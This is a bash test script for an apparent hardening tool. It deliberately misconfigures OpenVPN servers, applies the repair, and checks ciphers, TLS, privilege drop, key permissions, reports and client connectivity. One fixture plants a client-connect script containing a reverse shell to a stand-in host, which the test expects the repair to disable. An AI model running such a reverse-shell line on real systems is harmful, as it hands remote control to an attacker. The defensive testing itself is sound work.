#!/usr/bin/env bash
# lib/apps/vpn.sh, OpenVPN with the real program: a weak server is repaired on a stand-in Linux and a stand-in FreeBSD, starts
# again, and clients that already exist still connect. The container has no tun device: a small library stands in for it.
. "$(cd "$(dirname "$0")/.." && pwd)/lib/apps-harness.sh"
apps_need openvpn openvpn openssl iproute2 procps
apps_need tcc tcc libc6-dev
W=$HW/w; mkdir -p "$W"; TUN=$HW/tun.so
cat >"$HW/tun.c" <<'C'
#define _GNU_SOURCE
#include <dlfcn.h>
#include <string.h>
#include <stdarg.h>
#include <sys/socket.h>
#include <fcntl.h>
static int t = -1;
static int tun(const char *p) { int s[2]; if (strcmp(p, "/dev/net/tun")) return 0; socketpair(1, 2, 0, s); t = s[0]; return 1; }
int open(const char *p, int f, ...) { va_list a; int m; va_start(a, f); m = va_arg(a, int); va_end(a); if (tun(p)) return t; return ((int (*)(const char *, int, ...))dlsym(RTLD_NEXT, "open"))(p, f, m); }
int open64(const char *p, int f, ...) { va_list a; int m; va_start(a, f); m = va_arg(a, int); va_end(a); if (tun(p)) return t; return ((int (*)(const char *, int, ...))dlsym(RTLD_NEXT, "open64"))(p, f, m); }
int ioctl(int fd, unsigned long r, ...) { va_list a; void *v; va_start(a, r); v = va_arg(a, void *); va_end(a); if (fd == t && t >= 0) return 0; return ((int (*)(int, unsigned long, ...))dlsym(RTLD_NEXT, "ioctl"))(fd, r, v); }
C
tcc -shared -o "$TUN" "$HW/tun.c" -ldl || { echo "SKIP the tun stand-in could not be built"; exit 0; }
chmod 755 "$HW" "$TUN"
# Root in a container may not look into a process that gave up root, so ss does not name it. Here the server is the only one.
[[ -e /usr/bin/ss.real ]] || mv /usr/bin/ss /usr/bin/ss.real
printf '#!/bin/bash\n/usr/bin/ss.real "$@" | while IFS= read -r l; do [[ $l == *users:* ]] || l+=" users:((\\"openvpn\\",pid=$(cat %s/pid/openvpn* 2>/dev/null | head -1),fd=3))"; echo "$l"; done\n' "$SD" >/usr/bin/ss; chmod 755 /usr/bin/ss
(cd "$W" || exit; openssl req -x509 -newkey rsa:2048 -nodes -keyout ca.key -out ca.crt -subj /CN=ca -days 30
 for n in server client; do openssl req -newkey rsa:2048 -nodes -keyout $n.key -out $n.csr -subj /CN=$n; openssl x509 -req -in $n.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out $n.crt -days 30; done
 openssl dhparam -dsaparam -out dh1024.pem 1024; openssl dhparam -dsaparam -out dh2048.pem 2048
 openvpn --genkey secret ta.key) >"$HW/pki.log" 2>&1
new() { openvpn --compress migrate --show-ciphers >/dev/null 2>&1; }   # 2.6 and newer
put_keys() { local d=$1; mkdir -p "$d"; cp "$W"/{ca.crt,server.crt,server.key,ta.key,dh1024.pem,dh2048.pem} "$d"/; chmod 644 "$d"/*; }
start() { # unit, folder, file
  svc "$1"; svc_hook "$1" "cd $2; LD_PRELOAD=$TUN openvpn --cd $2 --config $3 --ifconfig-noexec --route-noexec \$(openvpn --disable-dco --show-ciphers >/dev/null 2>&1 && echo --disable-dco) >$HW/server.log 2>&1 & echo \$! >\$PIDFILE; for i in 1 2 3 4 5 6 7 8; do sleep 0.3; kill -0 \$! || exit 1; ss -Hlnu | grep -q ':1194 ' && sleep 0.3 && kill -0 \$! && exit 0; done; exit 1"
  "$FAKE/svc-do" restart "$1"; }
client() { # what the client has besides its keys -> 1 when it gets through
  printf 'client\ndev null\nproto udp\nremote 127.0.0.1 1194\nnobind\nca %s/ca.crt\ncert %s/client.crt\nkey %s/client.key\nremote-cert-eku ""\nverb 3\n%s\n' "$W" "$W" "$W" "$1" | grep -v eku >"$HW/client.conf"
  timeout 9 openvpn --config "$HW/client.conf" --ifconfig-noexec --route-noexec >"$HW/client.log" 2>&1 & local p=$! i
  for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16; do sleep 0.5; grep -q 'Initialization Sequence Completed' "$HW/client.log" && break; done
  kill $p 2>/dev/null; wait $p 2>/dev/null; grep -c 'Initialization Sequence Completed' "$HW/client.log"; }

for sys in linux freebsd; do
  apps_env $sys vpn
  if [[ $sys == linux ]]; then D=/etc/openvpn/server; C=$D/office.conf; U=openvpn-server@office; apps_conf "REQUIRED_SERVICES=($U)"
  else D=/usr/local/etc/openvpn; C=$D/openvpn.conf; U=openvpn; apps_conf 'REQUIRED_SERVICES=(openvpn)'; fi
  rm -rf /etc/openvpn/server /usr/local/etc/openvpn; put_keys $D
  printf '#!/bin/sh\nbash -i >& /dev/tcp/192.0.2.9/4444 0>&1 &\n' >$D/notify.sh; printf '#!/bin/sh\nexit 0\n' >$D/up.sh; chmod 777 $D/*.sh
  cat >$C <<'O'
# the office VPN
port 1194
proto udp
dev tun
ca ca.crt
cert server.crt
key server.key  # keep this secret
dh dh1024.pem
server 10.8.0.0 255.255.255.0
push "route 192.168.10.0 255.255.255.0"
keepalive 10 120
tls-auth ta.key 0
cipher BF-CBC
data-ciphers AES-128-GCM:none
tls-version-min 1.0
tls-cipher DEFAULT:@SECLEVEL=0
comp-lzo
push "comp-lzo yes"
allow-compression yes
script-security 3
up /etc/up-is-here
client-connect notify.sh
management 0.0.0.0 7505
duplicate-cn
;user nobody
;group nobody
verb 0
O
  sed -i "s,/etc/up-is-here,$D/up.sh," $C; chmod 666 $C
  start $U $D $C
  # A weak group of 1024 bits is refused by the library of these systems, so the server cannot run before the repair.
  sed -i 's/dh1024/dh2048/' $C; "$FAKE/svc-do" restart $U; eq "the weak server runs" 1 "$(ss -Hlnu | grep -c ':1194 ')"
  eq "an old client with compression connects before" 1 "$(client $'comp-lzo\ncipher BF-CBC\nkey-direction 1\ntls-auth '"$W/ta.key 1")"
  app_cycle $C $D/server.key $D/ta.key $D/up.sh $D/notify.sh
  eq "not root" "nobody $(id -gn nobody)" "$(app_v user $C) $(app_v group $C)"
  eq "keys survive giving up root" 2 "$(grep -cE '^persist-(key|tun)$' $C)"
  eq "ciphers" "AES-256-GCM AES-128-GCM" "$(app_v cipher $C) $(app_v data-ciphers $C)"
  eq "TLS" "1.2 0" "$(app_v tls-version-min $C) $(grep -c '^tls-cipher' $C)"
  eq "compression off" "no" "$(app_v allow-compression $C)"
  if new; then eq "clients are moved away from compression" "migrate 0" "$(app_v compress $C) $(grep -cE '^(comp-lzo|push "comp-lzo)' $C)"; else eq "compression off, packets keep their form" "no 1" "$(app_v comp-lzo $C) $(grep -c '^push "comp-lzo no"' $C)"; fi
  eq "the planted script is off, the other stays" "0 1" "$(grep -c '^client-connect' $C) $(grep -c '^up ' $C)"
  eq "the other one is named, and only root can change it" "1 755 root:root" "$(grep -c "REPORT.*runs $D/up.sh" "$OUT") $(mode $D/up.sh)"
  eq "scripts without passwords" 2 "$(app_v script-security $C)"
  eq "management local" 1 "$(grep -c '^management 127.0.0.1 7505$' $C)"
  eq "log" 3 "$(app_v verb $C)"
  eq "keys private" "600 root:root 600 root:root" "$(mode $D/server.key) $(mode $D/ta.key)"; eq "settings not writable" "644 root:root" "$(mode $C)"
  eq "shared certificates: only a report" "1 1" "$(grep -c '^duplicate-cn' $C) $(grep -c 'REPORT.*duplicate-cn' "$OUT")"
  eq "README's network kept" "1194 1 1" "$(app_v port $C) $(grep -c '^server 10.8.0.0 255.255.255.0' $C) $(grep -c '^push "route 192.168.10.0' $C)"
  eq "it runs, not as root" nobody "$(ps -o user= -p "$(cat "$SD/pid/$U")")"
  eq "the old client with compression still connects" 1 "$(client $'comp-lzo\ncipher BF-CBC\ntls-auth '"$W/ta.key 1")"
  eq "a plain client connects" 1 "$(client "tls-auth $W/ta.key 1")"
  apps_conf 'OPENVPN_DUPLICATE_CN="no"'; app_run --apply; eq "option: one connection a certificate" 0 "$(grep -c '^duplicate-cn' $C)"

  # ---- password logins, small group, revoked list, weak auth: what is only reported stays ----
  printf '#!/bin/sh\nexit 0\n' >$D/check.sh; chmod 755 $D/check.sh; : >$D/crl.pem
  printf 'port 1194\ndev tun\nca ca.crt\ncert server.crt\nkey server.key\ndh dh1024.pem\nserver 10.8.0.0 255.255.255.0\nkeepalive 10 120\ntls-auth ta.key 0\nauth MD5\nverify-client-cert none\nauth-user-pass-verify %s/check.sh via-env\nscript-security 3\nauth-user-pass-optional\nreneg-sec 0\ntls-version-min 1.2\n' $D >$C
  # The library here refuses such a group, so this server is down; the repair brings it up.
  "$FAKE/svc-do" stop $U; app_run --apply
  eq "group too small: repaired, and the server comes up" "none 1" "$(app_v dh $C) $("$FAKE/svc-do" status $U && ss -Hlnu | grep -c ':1194 ')"
  eq "password logins stay" "none 1 3 MD5" "$(app_v verify-client-cert $C) $(grep -c '^auth-user-pass-verify' $C) $(app_v script-security $C) $(app_v auth $C)"
  eq "reported" "1 1 1 1 1 1" "$(grep -c 'REPORT.*without a certificate' "$OUT") $(grep -c 'REPORT.*accepts every password' "$OUT") $(grep -c 'REPORT.*via-env' "$OUT") $(grep -c 'REPORT.*auth MD5' "$OUT") $(grep -c 'REPORT.*runs as root' "$OUT") $(grep -c 'REPORT.*crl.pem lists revoked' "$OUT")"
  eq "but a login needs a password" 0 "$(grep -c '^auth-user-pass-optional' $C)"
done

# ---------- two machines with one static key: both ends must change together ----------
apps_env linux vpn; apps_conf 'REQUIRED_SERVICES=(openvpn)'; rm -rf /etc/openvpn/server /etc/openvpn/*.conf; put_keys /etc/openvpn
printf 'dev tun\nport 1194\nifconfig 10.9.0.1 10.9.0.2\nsecret ta.key\ncipher BF-CBC\nauth SHA256\n' >/etc/openvpn/branch.conf; cp /etc/openvpn/branch.conf "$HW/static"; app_run --apply
eq "static key: reported, settings stay" "1 1 0 " "$(grep -c 'REPORT.*one static key' "$OUT") $(grep -c 'REPORT.*cipher BF-CBC in' "$OUT") $(grep -c 'REPORT.*auth SHA256 in' "$OUT") $(diff "$HW/static" /etc/openvpn/branch.conf)"
eq "static key: private" "600 root:root" "$(mode /etc/openvpn/ta.key)"; rm -f /etc/openvpn/branch.conf

# ---------- a server of the package's example, and a README setting that stays ----------
apps_env linux vpn; apps_conf 'REQUIRED_SERVICES=(openvpn)'; D=/etc/openvpn; rm -rf $D/server; mkdir -p $D/server; put_keys $D; chmod 600 $D/*.key
printf 'port 1194\nproto udp\ndev tun\nca ca.crt\ncert server.crt\nkey server.key  # This file should be kept secret\ndh dh2048.pem\ntopology subnet\nserver 10.8.0.0 255.255.255.0\nifconfig-pool-persist /tmp/ipp.txt\nkeepalive 10 120\npersist-key\npersist-tun\nstatus /tmp/openvpn-status.log\nverb 3\ncipher AES-256-CBC\nuser openvpn-is-not-here\n' >$D/server.conf
sed -i '$d' $D/server.conf; cp $D/server.conf "$HW/stock"
start openvpn@server $D $D/server.conf; app_cycle $D/server.conf $D/server.key
eq "example file: only the account and the TLS version" "group nogroup tls-version-min 1.2 user nobody " "$(diff "$HW/stock" $D/server.conf | sed -n 's/^> //p' | sort | tr '\n' ' ')"
eq "example file: a client connects" 1 "$(client '')"
# not readable for nobody: stays root, with the reason
mkdir -m 700 $D/ccd; printf 'client-config-dir ccd\n' >>"$HW/stock"; cp "$HW/stock" $D/server.conf; "$FAKE/svc-do" restart openvpn@server; app_run --apply
eq "per-client settings only root can read: stays root" " 1" "$(app_v user $D/server.conf) $(grep -c 'REPORT.*client-config-dir' "$OUT")"
# a setting the program refuses goes back, the others stay
printf 'frobnicate 1\n' >>$D/server.conf; chmod 644 $D/server.key; a=$(_state $D/server.conf); app_run --apply; eq "a file that is broken already is left alone" "$a" "$(_state $D/server.conf)"
apps_env linux vpn; app_run --audit; eq "not required: not reviewed" 1 "$(has 'OpenVPN server is installed but not in REQUIRED_SERVICES')"
apps_conf 'REQUIRED_SERVICES=(openvpn)' 'OPENVPN_FIX="no"'; cp "$HW/stock" $D/server.conf; a=$(_state $D/server.conf); app_run --apply; eq "OPENVPN_FIX=no changes nothing" "$a" "$(_state $D/server.conf)"
apps_end
